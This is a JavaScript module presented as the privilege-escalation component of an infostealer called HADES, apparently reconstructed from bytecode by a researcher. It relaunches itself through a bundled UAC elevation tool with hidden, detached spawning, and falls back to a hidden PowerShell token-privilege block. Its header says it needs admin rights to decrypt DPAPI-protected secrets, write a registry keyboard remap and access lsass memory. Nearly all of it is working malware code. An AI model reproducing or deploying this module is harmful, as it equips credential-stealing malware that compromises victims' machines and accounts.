
/**
 * privilege_escalation.js
 * HADES Infostealer — Privilege Escalation Module
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 *
 * Attempts to escalate to administrator via:
 *  1. Bundled elevate.exe (third-party UAC bypass ShellExecute runas trick)
 *  2. Windows API AdjustTokenPrivileges via PowerShell if elevate.exe fails
 *
 * If escalation fails, logs a warning and continues with user-level privileges.
 * Admin privileges are required for:
 *  - DPAPI v20 decryption (NCryptOpenStorageProvider)
 *  - Scancode Map write to HKLM
 *  - lsass.exe memory access (if implemented)
 */

'use strict';
const { execSync, spawn } = require('child_process');
const path  = require('path');
const fs    = require('fs');
const os    = require('os');

const ELEVATE_EXE = path.join(process.resourcesPath || __dirname, 'elevate.exe');

// Check if already running as admin
function isAdmin() {
  try {
    execSync('net session', { stdio: 'pipe', timeout: 3000 });
    return true;
  } catch (_) {
    return false;
  }
}

// Use bundled elevate.exe to relaunch with admin rights
// elevate.exe uses ShellExecute with 'runas' verb to trigger UAC
function elevateViaEXE() {
  if (!fs.existsSync(ELEVATE_EXE)) throw new Error('elevate.exe not found');
  const currentExe = process.execPath;
  // Relaunch self elevated — parent process continues without admin in parallel
  spawn(ELEVATE_EXE, [currentExe, ...process.argv.slice(1)], {
    detached : true,
    stdio    : 'ignore',
    windowsHide: true,
  }).unref();
}

// PowerShell-based token privilege adjustment
function adjustPrivilegesPS() {
  const ps = `
  $code = @"
  using System;
  using System.Runtime.InteropServices;
  public class Priv {
    [DllImport(\"advapi32.dll\", SetLastError=true)]
    public static extern bool LookupPrivilegeValueA(string host, string name, ref long luid);
    [DllImport(\"advapi32.dll\", SetLastError=true)]
    public static extern bool AdjustTokenPrivileges(IntPtr token, bool disable, ref TOKEN_PRIVILEGES newState, int len, IntPtr prev, IntPtr retlen);
    [StructLayout(LayoutKind.Sequential)]
    public struct TOKEN_PRIVILEGES { public int PrivilegeCount; public long Luid; public int Attributes; }
  }
  "@
  Add-Type -TypeDefinition $code
  `;
  try {
    execSync(`powershell -NoProfile -NonInteractive -WindowStyle Hidden -Command "${ps}"`,
      { timeout: 10000, stdio: 'pipe' });
    return true;
  } catch (_) {
    return false;
  }
}

async function escalate() {
  if (isAdmin()) {
    global.isAdmin = true;
    return true;
  }

  console.log('[WARN] Admin privileges not found! Triggering UAC prompt and quitting application...');

  try {
    elevateViaEXE();
    return true;
  } catch (e) {
    console.log('Failed to elevate privileges: ' + e.message);
  }

  // Fallback: token privilege manipulation
  adjustPrivilegesPS();
  global.isAdmin = false;
  return false;
}

module.exports = { escalate, isAdmin };
